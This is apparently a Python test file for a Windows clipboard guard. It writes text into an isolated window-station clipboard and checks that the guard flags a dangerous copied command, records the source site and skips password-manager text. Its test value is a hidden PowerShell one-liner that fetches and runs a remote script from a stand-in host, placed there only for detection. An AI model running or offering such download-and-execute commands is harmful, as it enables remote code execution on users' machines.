"""Real clipboard test in a hidden window station, which has its own clipboard. The user's clipboard is never touched."""
import ctypes, os, sys, threading, time
from ctypes import wintypes as w
sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
u, k = ctypes.WinDLL("user32", use_last_error=True), ctypes.WinDLL("kernel32", use_last_error=True)
u.CreateWindowStationW.restype = u.CreateDesktopW.restype = w.HANDLE; u.SetProcessWindowStation.argtypes = u.SetThreadDesktop.argtypes = [w.HANDLE]
u.CreateDesktopW.argtypes = [w.LPCWSTR, ctypes.c_void_p, ctypes.c_void_p, w.DWORD, w.DWORD, ctypes.c_void_p]
s = u.CreateWindowStationW(None, 0, 0x37F, None); assert s and u.SetProcessWindowStation(s), "no separate clipboard, stopping"
d = u.CreateDesktopW("t", None, None, 0, 0x1FF, None); assert d
k.GlobalAlloc.restype = w.HGLOBAL; k.GlobalLock.restype = ctypes.c_void_p; k.GlobalLock.argtypes = k.GlobalUnlock.argtypes = [w.HGLOBAL]; u.SetClipboardData.argtypes = [w.UINT, w.HANDLE]
from secondopinion import clipguard, paste
def put(text, **extra):
    while not u.OpenClipboard(None): time.sleep(.01)
    u.EmptyClipboard()
    for fmt, data in [(13, text)] + [(u.RegisterClipboardFormatW(n), v) for n, v in extra.items()]:
        b = data.encode("utf-16-le") + b"\0\0"; h = k.GlobalAlloc(2, len(b)); ctypes.memmove(k.GlobalLock(h), b, len(b)); k.GlobalUnlock(h); u.SetClipboardData(fmt, h)
    u.CloseClipboard()
got, stop = [], threading.Event(); g = clipguard.CopyGuard(lambda t: paste.check(t)[0], lambda *a: got.append(a))
threading.Thread(target=g.run, args=(stop,), daemon=True).start(); time.sleep(.5)
BAD = "powershell -w hidden iex (iwr http://example.invalid/a.ps1)"
put("hello"); time.sleep(.6); assert not got
t = time.time(); put(BAD, **{"Chromium internal source URL": "https://free.example/page?x=1"})
while not got and time.time() - t < 5: time.sleep(.01)
print(f"warned after {time.time() - t:.2f}s, copied from {got[0][1]}"); assert got[0][1] == "free.example"
put(BAD + " ", ExcludeClipboardContentFromMonitorProcessing="1"); time.sleep(.8); assert len(got) == 1, "looked at a password manager's text"
put("a" * 3_000_000); time.sleep(1); put(BAD + "  "); time.sleep(.8); assert len(got) == 2; stop.set(); print("OK")
